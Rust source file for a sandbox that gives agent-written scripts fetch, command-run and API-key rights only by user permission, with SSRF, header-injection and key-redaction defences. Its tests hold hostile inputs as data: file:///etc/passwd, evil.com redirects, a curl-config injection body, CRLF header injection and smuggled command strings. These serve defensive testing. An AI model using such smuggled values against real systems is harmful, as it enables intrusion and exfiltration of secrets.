//! What a script reaches outside its engine (`luau.rs`), each only by a right that the user gave:
//! fetch from a named host, run an exact command, and use a key by its name.
//!
//! A right is a line of the allow list (`allowed.rs`), for one script of one maker. It is looked up
//! at each call, so that one taken back holds at once, also in a script that runs.
//!
//! An address is hostile, and so is the name server behind it. We resolve the name ourselves, refuse
//! it if any of its addresses is not one of the public internet or is this computer's own, and have
//! curl connect to just those. Each redirect goes through the same, and needs a right of its own.

use std::{
    collections::{BTreeMap, BTreeSet},
    net::{IpAddr, Ipv4Addr, Ipv6Addr, UdpSocket},
    path::Path,
    process::Stdio,
    time::Duration,
};

use bunshn_client::words::visible;
use serde_json::{Map, Value, json};
use tokio::{
    io::{AsyncReadExt as _, AsyncWriteExt as _},
    process::Command,
    time::timeout,
};

use crate::{forge::quote, job};

/// Of each kind, in one script.
const MOST: usize = 10;
const COMMAND_MAX: usize = 1000;
const URL_MAX: usize = 4000;
const REDIRECTS: usize = 5;
const FETCH_LIMIT: Duration = Duration::from_secs(20);
const RUN_LIMIT: Duration = Duration::from_secs(30);
/// Of an answer, and of what a command prints. It has to fit into the engine.
const ANSWER_MAX: usize = 1 << 20;
const PRINT_MAX: usize = 256 * 1024;
/// Of an answer that is read as JSON at once.
const JSON_MAX: usize = 256 * 1024;

/// What a script says it needs.
#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct Wants {
    pub fetch: BTreeSet<String>,
    pub run: BTreeSet<String>,
    /// Name to host.
    pub keys: BTreeMap<String, String>,
}

/// One of them, as a line of the allow list has it.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Right {
    pub kind: &'static str,
    /// The host, the command or the name of the key.
    pub what: String,
    /// The folder of a command, or the host of a key.
    pub at: Option<String>,
}

impl Right {
    pub fn text(&self) -> String {
        let at = self.at.as_deref().unwrap_or_default();
        match self.kind {
            "fetch" => format!("Fetch from {}", self.what),
            "key" => format!("Use the key \u{201c}{}\u{201d} at {at}", self.what),
            _ => self.what.clone(),
        }
    }
}

fn texts(v: &Value, name: &str) -> Result<Vec<String>, String> {
    let list = match v {
        Value::Null => return Ok(Vec::new()),
        Value::Array(list) => list,
        _ => return Err(format!("script.{name}: has to be a list")),
    };
    if list.len() > MOST {
        return Err(format!("script.{name}: at most {MOST}"));
    }
    let text = |v: &Value| v.as_str().map(str::to_owned);
    let all: Option<Vec<_>> = list.iter().map(text).collect();
    all.ok_or_else(|| format!("script.{name}: has to be a list of texts"))
}

impl Wants {
    /// From what an agent writes. Everything here is shown to the user as it is, or refused.
    pub fn read(script: &Value) -> Result<Self, String> {
        let mut out = Self::default();
        for h in texts(&script["fetch"], "fetch")? {
            let h = h.to_ascii_lowercase();
            host(&h).map_err(|why| format!("script.fetch: {why}"))?;
            out.fetch.insert(h);
        }
        for c in texts(&script["run"], "run")? {
            // Nothing may push a part of it out of sight, or look like another right.
            let gap = c.contains("   ") || c.chars().any(|c| c != ' ' && c.is_whitespace());
            if c.trim().is_empty() || c.len() > COMMAND_MAX || gap || visible(&c) != c {
                return Err(format!(
                    "script.run: a command is one line of at most {COMMAND_MAX} bytes, with nothing \
                     hidden in it and no wide gaps"
                ));
            }
            out.run.insert(c);
        }
        let keys = match &script["keys"] {
            Value::Null => &Map::new(),
            Value::Object(o) => o,
            _ => return Err("script.keys: has to be {\"Name\": \"the host it goes to\"}".into()),
        };
        if keys.len() > MOST {
            return Err(format!("script.keys: at most {MOST}"));
        }
        for (name, to) in keys {
            let to = to.as_str().unwrap_or_default().to_ascii_lowercase();
            let ok = |c: char| c.is_ascii_alphanumeric() || matches!(c, '-' | '_');
            if name.is_empty() || name.len() > 32 || !name.chars().all(ok) {
                return Err(
                    "script.keys: a name has only letters, digits, - and _, at most 32. Never the \
                     key itself: the user enters it where you do not see it"
                        .into(),
                );
            }
            if !out.fetch.contains(&to) {
                return Err(format!(
                    "script.keys.{name}: has to be the one host it goes to, which is also in fetch"
                ));
            }
            out.keys.insert(name.clone(), to);
        }
        Ok(out)
    }

    /// As it is kept: `read` takes it again.
    pub fn json(&self) -> Value {
        json!({"fetch": self.fetch, "run": self.run, "keys": self.keys})
    }

    /// `folder`: where its commands run.
    pub fn rights(&self, folder: &str) -> Vec<Right> {
        let right = |kind, what: &String, at: Option<&str>| Right {
            kind,
            what: what.clone(),
            at: at.map(str::to_owned),
        };
        let fetch = self.fetch.iter().map(|h| right("fetch", h, None));
        let run = self.run.iter().map(|c| right("run", c, Some(folder)));
        let keys = self.keys.iter().map(|(k, h)| right("key", k, Some(h)));
        fetch.chain(run).chain(keys).collect()
    }
}

// --- Addresses ---

/// Whether `name` is a host by name, written in the one way there is. Numbers are none, in no
/// spelling: the last label begins with a letter.
fn host(name: &str) -> Result<(), String> {
    let label = |l: &str| {
        (1..=63).contains(&l.len())
            && !l.starts_with('-')
            && !l.ends_with('-')
            && (l.bytes()).all(|b| b.is_ascii_lowercase() || b.is_ascii_digit() || b == b'-')
    };
    let last = name.rsplit('.').next().unwrap_or_default();
    let named = last.starts_with(|c: char| c.is_ascii_lowercase());
    match name.len() <= 253 && name.contains('.') && named && name.split('.').all(label) {
        true => Ok(()),
        false => Err(format!(
            "{:?} is not a host by name, such as api.example.com",
            name.chars().take(80).collect::<String>()
        )),
    }
}

/// The host of an address, and the address as curl gets it.
fn parse(url: &str) -> Result<(String, String), String> {
    if url.len() > URL_MAX || !url.bytes().all(|b| (0x21..0x7f).contains(&b)) || url.contains('\\')
    {
        return Err("the address is too long, or has characters that have to be encoded".into());
    }
    let (scheme, rest) = url.split_at(url.len().min(8));
    if !scheme.eq_ignore_ascii_case("https://") {
        return Err("the address has to begin with https://".into());
    }
    let end = rest.find(['/', '?', '#']).unwrap_or(rest.len());
    let (name, path) = rest.split_at(end);
    // Also no name, password or port.
    let name = name.to_ascii_lowercase();
    host(&name)?;
    let path = path.split('#').next().unwrap_or_default();
    let slash = if path.starts_with('/') { "" } else { "/" };
    let url = format!("https://{name}{slash}{path}");
    Ok((name, url))
}

/// Whether it is out on the internet, and not a part of it with another meaning.
fn public(ip: IpAddr) -> bool {
    match ip {
        IpAddr::V4(ip) => public_v4(ip),
        IpAddr::V6(ip) => public_v6(ip),
    }
}

fn public_v4(ip: Ipv4Addr) -> bool {
    let [a, b, c, _] = ip.octets();
    !matches!(
        (a, b, c),
        (0 | 10 | 127 | 224.., ..)
            | (100, 64..=127, _)
            | (169, 254, _)
            | (172, 16..=31, _)
            | (192, 168, _)
            | (192, 0, 0 | 2)
            | (192, 88, 99)
            | (198, 18 | 19, _)
            | (198, 51, 100)
            | (203, 0, 113)
    )
}

/// Only 2000::/3, without what stands for an IPv4 address or is for documents and tests.
fn public_v6(ip: Ipv6Addr) -> bool {
    let [a, b, ..] = ip.segments();
    a & 0xe000 == 0x2000
        && !(a == 0x2001 && (b < 0x200 || b == 0xdb8))
        && a != 0x2002
        && !(a == 0x3fff && b < 0x1000)
}

/// Whether this computer has it: only then can something listen there. Of IPv6 also what is in the
/// same network, as the devices at home have public addresses too.
fn own(ip: IpAddr) -> bool {
    if UdpSocket::bind((ip, 0)).is_ok() {
        return true;
    }
    let IpAddr::V6(to) = ip else { return false };
    // Nothing is sent: this only says from which address it would be.
    let from = UdpSocket::bind((Ipv6Addr::UNSPECIFIED, 0)).and_then(|s| {
        s.connect((to, 443))?;
        s.local_addr()
    });
    matches!(from.map(|a| a.ip()), Ok(IpAddr::V6(from)) if from.segments()[..4] == to.segments()[..4])
}

fn may_connect(host: &str, all: &[IpAddr]) -> Result<(), String> {
    match all {
        [] => Err(format!("{host} has no address")),
        // One of them is enough to refuse: else it is chance which one is taken.
        all if all.iter().any(|ip| !public(*ip) || own(*ip)) => Err(format!(
            "{host} is in a private network or on this computer, where no script may go"
        )),
        _ => Ok(()),
    }
}

// --- Fetch ---

/// What a script may use, looked up at each step.
pub trait Gate: Send + Sync {
    fn may(&self, kind: &str, what: &str, at: Option<&str>) -> Result<(), String>;
    /// The value of the key `name`, if it may go to `host`.
    fn key(&self, name: &str, host: &str) -> Result<String, String>;
    /// What no script may see, whichever call it was sent with.
    fn secrets(&self) -> Vec<String>;
}

struct Ask {
    method: String,
    headers: Vec<(String, String)>,
    body: Option<String>,
}

impl Ask {
    fn read(options: &Value) -> Result<Self, String> {
        let options = match options {
            Value::Null => &Map::new(),
            Value::Object(o) => o,
            // An empty table.
            Value::Array(a) if a.is_empty() => &Map::new(),
            _ => return Err("the second argument has to be a table".into()),
        };
        for name in options.keys() {
            if !matches!(&**name, "method" | "headers" | "body" | "json") {
                return Err("fetch takes method, headers, body and json".into());
            }
        }
        let get = |name| options.get(name).unwrap_or(&Value::Null);
        let mut headers = Vec::new();
        for (name, value) in get("headers").as_object().into_iter().flatten() {
            let value = match value {
                Value::String(s) => s.clone(),
                Value::Number(n) => n.to_string(),
                _ => return Err(format!("the header {name} has to be a text")),
            };
            header(name, &value)?;
            headers.push((name.clone(), value));
        }
        let body = match (get("body"), get("json")) {
            (Value::Null, Value::Null) => None,
            (Value::String(s), Value::Null) if !s.contains('\0') => Some(s.clone()),
            (Value::Null, v) => {
                if !headers
                    .iter()
                    .any(|h| h.0.eq_ignore_ascii_case("content-type"))
                {
                    headers.push(("Content-Type".into(), "application/json".into()));
                }
                Some(v.to_string())
            }
            _ => return Err("give one of body, a text, and json".into()),
        };
        let method = match get("method") {
            Value::Null if body.is_some() => "POST",
            Value::Null => "GET",
            v => v.as_str().unwrap_or_default(),
        };
        if !matches!(method, "GET" | "POST" | "PUT" | "PATCH" | "DELETE") {
            return Err("method has to be GET, POST, PUT, PATCH or DELETE".into());
        }
        if method == "GET" && body.is_some() {
            return Err("GET has no body".into());
        }
        Ok(Self {
            method: method.to_owned(),
            headers,
            body,
        })
    }
}

/// What would change who is asked, or where the request ends, is not the script's to say.
fn header(name: &str, value: &str) -> Result<(), String> {
    let low = name.to_ascii_lowercase();
    let taken = [
        "host",
        "connection",
        "upgrade",
        "te",
        "trailer",
        "expect",
        "keep-alive",
        // A part of a key would not be known as one.
        "range",
    ];
    let ok = (1..=64).contains(&name.len())
        && name.bytes().all(|b| b.is_ascii_alphanumeric() || b == b'-')
        && !taken.contains(&&*low)
        && !["proxy-", "content-length", "transfer-"]
            .iter()
            .any(|s| low.starts_with(s));
    let clean = value.len() <= 4000 && !value.chars().any(char::is_control);
    match ok && clean && !value.trim().is_empty() {
        true => Ok(()),
        false => Err(format!(
            "the header {:?} cannot be set, or has a value that cannot be sent",
            name.chars().take(64).collect::<String>()
        )),
    }
}

/// `value` with its `{key:NAME}`s.
fn with_keys(value: &str, host: &str, gate: &dyn Gate) -> Result<String, String> {
    let (mut out, mut rest) = (String::new(), value);
    while let Some((before, after)) = rest.split_once("{key:") {
        let (name, after) = after.split_once('}').ok_or("a {key:NAME} has no end")?;
        out.push_str(before);
        out.push_str(&gate.key(name, host)?);
        rest = after;
    }
    out.push_str(rest);
    Ok(out)
}

/// All that would show a key: as it is, and as an answer might write it.
pub fn forms(key: &str) -> Vec<String> {
    let json = json!(key).to_string();
    let json = &json[1..json.len() - 1];
    // PHP and Go write these in their own way.
    let go = ['&', '<', '>'].iter().fold(json.to_owned(), |s, c| {
        s.replace(*c, &format!("\\u{:04x}", *c as u32))
    });
    let mut all = vec![
        key.to_owned(),
        crate::http::encode(key),
        crate::http::encode(key).replace('/', "%2F"),
        json.to_owned(),
        json.replace('/', "\\/"),
        go,
    ];
    all.retain(|s| s.len() >= 6);
    all.sort_by_key(|s| std::cmp::Reverse(s.len()));
    all.dedup();
    all
}

/// Why a key that the user entered cannot be one.
pub fn is_key(key: &str) -> Result<(), String> {
    // A shorter one could not be taken out of answers.
    match (8..=4000).contains(&key.len()) && key.bytes().all(|b| (0x20..0x7f).contains(&b)) {
        true => Ok(()),
        false => Err("that is not a key: it has to be one line of 8 characters or more".into()),
    }
}

/// `fetch(address, { method, headers, body, json })`.
pub async fn fetch(args: &[Value], gate: &dyn Gate) -> Result<Value, String> {
    let done = fetching(args, gate).await;
    // Whatever comes back, and whatever went wrong: a host may say a key in a later answer too.
    let secrets = gate.secrets();
    let hide = |mut text: String| {
        crate::shared::clean_text(&mut text, &secrets);
        text
    };
    let (status, text) = done.map_err(hide)?;
    Ok(told(status, text, &secrets))
}

/// An answer as the script gets it. A long one it reads itself, with `json.decode`, which counts
/// what that takes.
fn told(status: u64, mut text: String, secrets: &[String]) -> Value {
    let mut json = match text.len() <= JSON_MAX {
        true => serde_json::from_str(&text).unwrap_or_default(),
        false => Value::Null,
    };
    crate::shared::clean(&mut json, secrets);
    crate::shared::clean_text(&mut text, secrets);
    let mut out = Map::new();
    out.insert("status".into(), status.into());
    out.insert("ok".into(), (200..300).contains(&status).into());
    out.insert("text".into(), text.into());
    out.insert("json".into(), json);
    Value::Object(out)
}

async fn fetching(args: &[Value], gate: &dyn Gate) -> Result<(u64, String), String> {
    let first = args.first().and_then(Value::as_str);
    let mut url = first.ok_or("fetch needs an address")?.to_owned();
    let mut ask = Ask::read(args.get(1).unwrap_or(&Value::Null))?;
    let mut from = None;
    for _ in 0..=REDIRECTS {
        let (name, whole) = parse(&url)?;
        gate.may("fetch", &name, None).map_err(|why| match &from {
            Some(from) => format!("{from} leads on to {name}: {why}"),
            None => why,
        })?;
        let mut headers = Vec::new();
        for (header, value) in &ask.headers {
            let same = from.as_ref().is_none_or(|from| *from == name);
            if !same && value.contains("{key:") {
                continue;
            }
            headers.push((header, with_keys(value, &name, gate)?));
        }
        let (status, text, to) = one(&name, &whole, &ask, &headers).await?;
        if !(300..400).contains(&status) || to.is_empty() {
            return Ok((status, text));
        }
        if status == 303 || (matches!(status, 301 | 302) && ask.method == "POST") {
            (ask.method, ask.body) = ("GET".into(), None);
        }
        // A key goes no further than where the script sent it itself.
        if from.as_ref().is_some_and(|from| *from != name) {
            ask.headers.retain(|h| !h.1.contains("{key:"));
        }
        (url, from) = (to, Some(name));
    }
    Err("it leads on too often".into())
}

/// One request, without following where it leads: the status, the text, and where that is.
async fn one(
    host: &str,
    url: &str,
    ask: &Ask,
    headers: &[(&String, String)],
) -> Result<(u64, String, String), String> {
    let found = timeout(
        Duration::from_secs(10),
        tokio::net::lookup_host((host, 443)),
    )
    .await;
    let found = found.ok().and_then(Result::ok);
    let found = found.ok_or_else(|| format!("{host} was not found"))?;
    let all: Vec<IpAddr> = found.map(|a| a.ip()).collect();
    may_connect(host, &all)?;
    let (ok, out, err) = curl(&settings(host, &all, url, ask, headers)).await?;
    if !ok {
        let why = String::from_utf8_lossy(&err);
        let why = why.lines().next().unwrap_or_default().trim();
        return Err(format!("{host} did not answer: {why}"));
    }
    answer(&out).ok_or_else(|| format!("{host} gave no answer"))
}

/// What curl adds at the end comes after all that the host sent.
fn answer(out: &[u8]) -> Option<(u64, String, String)> {
    let end = out.iter().rposition(|b| *b == b'\n')?;
    let said = std::str::from_utf8(&out[end + 1..]).ok()?;
    let (status, to) = said.split_once(' ')?;
    let text = String::from_utf8_lossy(&out[..end]).into_owned();
    Some((status.parse().ok()?, text, to.to_owned()))
}

fn settings(
    host: &str,
    all: &[IpAddr],
    url: &str,
    ask: &Ask,
    headers: &[(&String, String)],
) -> String {
    let to: Vec<String> = (all.iter().collect::<BTreeSet<_>>().into_iter())
        .map(|ip| match ip {
            IpAddr::V4(ip) => ip.to_string(),
            IpAddr::V6(ip) => format!("[{ip}]"),
        })
        .collect();
    let mut out = String::from("silent\nshow-error\ngloboff\nproto = \"=https\"\n");
    let mut set = |name: &str, value: &str| {
        out.push_str(&format!("{name} = {}\n", quote(value)));
    };
    // A proxy would look the name up again.
    set("proxy", "");
    set("noproxy", "*");
    set("resolve", &format!("{host}:443:{}", to.join(",")));
    set("url", url);
    set("request", &ask.method);
    set("max-time", &FETCH_LIMIT.as_secs().to_string());
    set("write-out", "\\n%{http_code} %{redirect_url}");
    if !headers
        .iter()
        .any(|h| h.0.eq_ignore_ascii_case("user-agent"))
    {
        set("user-agent", "Bunshn");
    }
    for (name, value) in headers {
        set("header", &format!("{name}: {value}"));
    }
    if let Some(body) = &ask.body {
        set("data-raw", body);
    }
    out
}

#[allow(clippy::disallowed_methods)]
async fn curl(settings: &str) -> Result<(bool, Vec<u8>, Vec<u8>), String> {
    let program = bunshn_update::system_program("curl").map_err(|e| e.to_string())?;
    let mut cmd = Command::new(program);
    // First: it does not read the user's own settings then.
    cmd.args(["-q", "-K", "-"]);
    let limit = FETCH_LIMIT + Duration::from_secs(5);
    let (code, out, err) = bounded(cmd, settings, ANSWER_MAX, limit).await?;
    Ok((code == Some(0), out, err))
}

// --- Run ---

/// `run(command)`: one that the user has read, as it is, in the folder they saw.
pub async fn run(args: &[Value], folder: &str, gate: &dyn Gate) -> Result<Value, String> {
    let [Value::String(command)] = args else {
        return Err("run takes one command, as it stands in the script's run".into());
    };
    gate.may("run", command, Some(folder))?;
    // Links of the folder that were pointed elsewhere since.
    let now = crate::files::dunce_canon(Path::new(folder)).map_err(|_| "its folder is gone")?;
    if now != Path::new(folder) {
        return Err("its folder has become another one".into());
    }
    let (code, out, err) = bounded(in_shell(command, folder), "", PRINT_MAX, RUN_LIMIT).await?;
    let text = |b: Vec<u8>| String::from_utf8_lossy(&b).replace("\r\n", "\n");
    Ok(json!({"ok": code == Some(0), "code": code, "out": text(out), "err": text(err)}))
}

#[allow(clippy::disallowed_methods)]
fn in_shell(command: &str, folder: &str) -> Command {
    let (shell, name) = crate::runs::shell();
    let mut cmd = Command::new(shell);
    if name.contains("PowerShell") {
        let command = format!("{command}\n{}", crate::runs::POWERSHELL_EXIT);
        cmd.args(["-NoLogo", "-NoProfile", "-NonInteractive", "-Command"]);
        cmd.arg(command);
    } else {
        cmd.args(["-c", command]);
    }
    cmd.current_dir(folder);
    cmd
}

/// Run `cmd` to its end with `input`. Past a limit, or when this is given up, it ends with all that
/// it started.
async fn bounded(
    mut cmd: Command,
    input: &str,
    max: usize,
    limit: Duration,
) -> Result<(Option<i32>, Vec<u8>, Vec<u8>), String> {
    cmd.stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .kill_on_drop(true);
    job::prepare(&mut cmd);
    let mut child = cmd
        .spawn()
        .map_err(|e| format!("it could not start: {e}"))?;
    let _tree = job::contain(&child);
    let pipes = (child.stdin.take(), child.stdout.take(), child.stderr.take());
    let (Some(mut stdin), Some(stdout), Some(stderr)) = pipes else {
        return Err("it could not start".into());
    };
    let feed = async move {
        // It may end without reading it all.
        let _ = stdin.write_all(input.as_bytes()).await;
        drop(stdin);
        Ok(())
    };
    async fn read(pipe: impl tokio::io::AsyncRead + Unpin, max: usize) -> Result<Vec<u8>, String> {
        let mut all = Vec::new();
        let done = pipe.take(max as u64 + 1).read_to_end(&mut all).await;
        done.map_err(|e| e.to_string())?;
        match all.len() > max {
            true => Err(format!("it gave more than {} KB", max / 1024)),
            false => Ok(all),
        }
    }
    let all = async {
        let (_, out, err) = tokio::try_join!(feed, read(stdout, max), read(stderr, max))?;
        let status = child.wait().await.map_err(|e| e.to_string())?;
        Ok((status.code(), out, err))
    };
    let slow = |_| format!("it took more than {} s", limit.as_secs());
    timeout(limit, all).await.map_err(slow)?
}

#[cfg(test)]
mod tests {
    use super::*;

    struct Only(&'static str);

    impl Gate for Only {
        fn may(&self, kind: &str, what: &str, _: Option<&str>) -> Result<(), String> {
            match what == self.0 {
                true => Ok(()),
                false => Err(format!("this script has no right to {kind} {what}")),
            }
        }

        fn key(&self, name: &str, host: &str) -> Result<String, String> {
            match (name, host) {
                ("Linear", "api.linear.app") => Ok("lin_0123456789".into()),
                _ => Err(format!("no key {name} for {host}")),
            }
        }

        fn secrets(&self) -> Vec<String> {
            Vec::new()
        }
    }

    #[test]
    fn an_address_has_one_reading() {
        let good = |url, want: (&str, &str)| {
            let (host, whole) = parse(url).unwrap();
            assert_eq!((&*host, &*whole), want);
        };
        good(
            "HTTPS://Api.Example.com/a?b=c#d",
            ("api.example.com", "https://api.example.com/a?b=c"),
        );
        good("https://a.b?x", ("a.b", "https://a.b/?x"));
        for bad in [
            "http://example.com/",
            "file:///etc/passwd",
            "https://",
            "https:///x",
            "https://localhost/",
            "https://127.0.0.1/",
            "https://0x7f.1/",
            "https://0x7f.0x1/",
            "https://2130706433/",
            "https://[::1]/",
            "https://example.com:8443/",
            "https://a@example.com/",
            "https://example.com\\@evil.com/",
            "https://example.com./",
            "https://exa mple.com/",
            "https://ex\u{e4}mple.com/",
            "https://example.com/\nurl = x",
            "https://-a.com/",
            "https://a..com/",
            "https://{a,b}.com/",
            "h\u{e4}ttps://a.com",
        ] {
            assert!(parse(bad).is_err(), "{bad}");
        }
    }

    #[test]
    fn only_the_public_internet_is_reached() {
        let ip = |s: &str| s.parse::<IpAddr>().unwrap();
        for no in [
            "0.0.0.0",
            "10.1.2.3",
            "100.64.0.1",
            "127.0.0.1",
            "127.9.9.9",
            "169.254.169.254",
            "172.16.0.1",
            "172.31.255.255",
            "192.0.0.1",
            "192.168.1.1",
            "198.18.0.1",
            "224.0.0.1",
            "255.255.255.255",
            "::",
            "::1",
            "::ffff:127.0.0.1",
            "::127.0.0.1",
            "64:ff9b::7f00:1",
            "fe80::1",
            "fc00::1",
            "fd12::1",
            "ff02::1",
            "2002:7f00:1::",
            "2001::1",
            "2001:db8::1",
        ] {
            assert!(!public(ip(no)), "{no}");
        }
        for yes in [
            "1.1.1.1",
            "172.32.0.1",
            "100.128.0.1",
            "2606:4700::1111",
            "2001:4860::1",
        ] {
            assert!(public(ip(yes)), "{yes}");
        }
        assert!(own(ip("127.0.0.1")) && !own(ip("1.1.1.1")));
        // One private address among public ones.
        assert!(may_connect("a.b", &[ip("1.1.1.1"), ip("10.0.0.1")]).is_err());
        assert!(may_connect("a.b", &[]).is_err());
        assert!(may_connect("a.b", &[ip("1.1.1.1")]).is_ok());
    }

    #[test]
    fn a_script_says_what_it_needs() {
        let good = json!({"fetch": ["API.linear.app"], "run": ["git log -1"],
            "keys": {"Linear": "api.linear.app"}});
        let wants = Wants::read(&good).unwrap();
        assert_eq!(Wants::read(&wants.json()).unwrap(), wants);
        let texts: Vec<_> = wants.rights("C:/x").iter().map(Right::text).collect();
        assert_eq!(
            texts,
            [
                "Fetch from api.linear.app",
                "git log -1",
                "Use the key \u{201c}Linear\u{201d} at api.linear.app"
            ]
        );
        for bad in [
            json!({"fetch": "a.b"}),
            json!({"fetch": ["*.linear.app"]}),
            json!({"fetch": ["localhost"]}),
            json!({"fetch": ["192.168.0.1"]}),
            json!({"run": ["git log\u{202e}"]}),
            json!({"run": [""]}),
            json!({"run": ["git log\ncurl x"]}),
            json!({"run": ["git log      ; curl x"]}),
            json!({"keys": {"Linear": "api.linear.app"}}),
            json!({"fetch": ["a.b"], "keys": {"x y": "a.b"}}),
            json!({"fetch": ["a.b"], "keys": ["x"]}),
        ] {
            assert!(Wants::read(&bad).is_err(), "{bad}");
        }
    }

    #[test]
    fn what_goes_to_curl_is_only_what_was_meant() {
        let ask = json!({"method": "POST", "body": "@/etc/passwd\"\nurl = \"https://evil.com",
            "headers": {"X-A": "b"}});
        let ask = Ask::read(&ask).unwrap();
        let headers: Vec<_> = ask.headers.iter().map(|(n, v)| (n, v.clone())).collect();
        let all = ["1.1.1.1".parse().unwrap(), "2606:4700::1".parse().unwrap()];
        let set = settings("a.b", &all, "https://a.b/", &ask, &headers);
        assert_eq!(set.lines().filter(|l| l.starts_with("url")).count(), 1);
        assert!(
            set.contains("resolve = \"a.b:443:1.1.1.1,[2606:4700::1]\"\n"),
            "{set}"
        );
        for bad in [
            json!({"headers": {"Host": "x"}}),
            json!({"headers": {"X": "a\r\nHost: b"}}),
            json!({"headers": {"X:": "a"}}),
            json!({"headers": {"Content-Length": "1"}}),
            json!({"headers": {"Proxy-Authorization": "a"}}),
            json!({"method": "CONNECT"}),
            json!({"body": "x", "json": 1}),
            json!({"proxy": "x"}),
        ] {
            assert!(Ask::read(&bad).is_err(), "{bad}");
        }
        // The host cannot say it for curl.
        let (status, text, to) = answer(b"x\n200 https://a.b/\n302 https://c.d/").unwrap();
        assert_eq!((status, &*to), (302, "https://c.d/"));
        assert_eq!(text, "x\n200 https://a.b/");
    }

    #[test]
    fn a_key_goes_to_its_host_only() {
        let gate = Only("api.linear.app");
        let put = |v: &str, host: &str| with_keys(v, host, &gate);
        let put_in = put("Bearer {key:Linear}", "api.linear.app").unwrap();
        assert_eq!(put_in, "Bearer lin_0123456789");
        assert!(put("{key:Linear}", "evil.com").is_err());
        assert!(put("{key:Other}", "api.linear.app").is_err());
        assert!(put("{key:Linear", "api.linear.app").is_err());
        // However the host says it.
        for said in [
            r#""ab/cd&efgh""#,
            r#""ab\/cd&efgh""#,
            r#""ab/cd\u0026efgh""#,
            r#""x ab%2Fcd%26efgh""#,
            r#""\u0061b/cd&efgh""#,
        ] {
            let out = told(200, format!("{{\"a\":{said}}}"), &forms("ab/cd&efgh"));
            assert!(
                out["json"]["a"].as_str().unwrap().contains("[secret]"),
                "{out}"
            );
        }
        assert_eq!(
            told(200, format!("[{}1]", "1,".repeat(JSON_MAX)), &[])["json"],
            Value::Null
        );
        assert!(is_key("short").is_err() && is_key("long enough\r\nX: y").is_err());
    }

    #[tokio::test]
    async fn nothing_is_asked_without_a_right() {
        let gate = Only("nothing");
        let why = fetch(&[json!("https://example.com/")], &gate).await;
        assert!(why.unwrap_err().contains("no right"));
        // A right to a name that leads to this computer is of no use.
        let gate = Only("localhost.localdomain");
        let why = fetch(&[json!("https://localhost.localdomain/")], &gate).await;
        assert!(why.is_err());
        let dir = crate::temp::temp_dir("reach");
        let dir = crate::files::dunce_canon(&dir).unwrap();
        let folder = dir.to_str().unwrap();
        assert!(
            run(&[json!("echo a; echo b")], folder, &Only("echo a"))
                .await
                .is_err()
        );
        let ran = run(&[json!("echo a")], folder, &Only("echo a"))
            .await
            .unwrap();
        assert_eq!((&ran["out"], &ran["code"]), (&json!("a\n"), &json!(0)));
        let ran = run(&[json!("exit 3")], folder, &Only("exit 3"))
            .await
            .unwrap();
        assert_eq!((&ran["ok"], &ran["code"]), (&json!(false), &json!(3)));
    }

    /// Over the real network, with the system's curl.
    #[tokio::test]
    #[ignore = "needs the internet"]
    async fn the_web_answers() {
        let got = fetch(
            &[json!("https://github.com/robots.txt")],
            &Only("github.com"),
        )
        .await;
        let got = got.unwrap();
        assert_eq!(got["status"], 200, "{got}");
        assert!(got["text"].as_str().unwrap().contains("User-agent"));
        // It leads on to another host, for which there is no right.
        let github = [json!("https://www.github.com/")];
        let why = fetch(&github, &Only("www.github.com")).await.unwrap_err();
        assert!(why.contains("leads on to github.com"), "{why}");
    }

    #[tokio::test]
    async fn a_command_that_goes_on_or_prints_on_is_ended() {
        let dir = std::env::temp_dir();
        let dir = dir.to_str().unwrap();
        let limit = Duration::from_secs(20);
        let long = match cfg!(windows) {
            true => "while ($true) { 'xxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx' }",
            false => "yes",
        };
        let why = bounded(in_shell(long, dir), "", 1000, limit).await;
        assert!(why.unwrap_err().contains("more than"));
        let limit = Duration::from_secs(1);
        let why = bounded(in_shell("sleep 30", dir), "", 1000, limit).await;
        assert!(why.unwrap_err().contains("took"));
    }
}
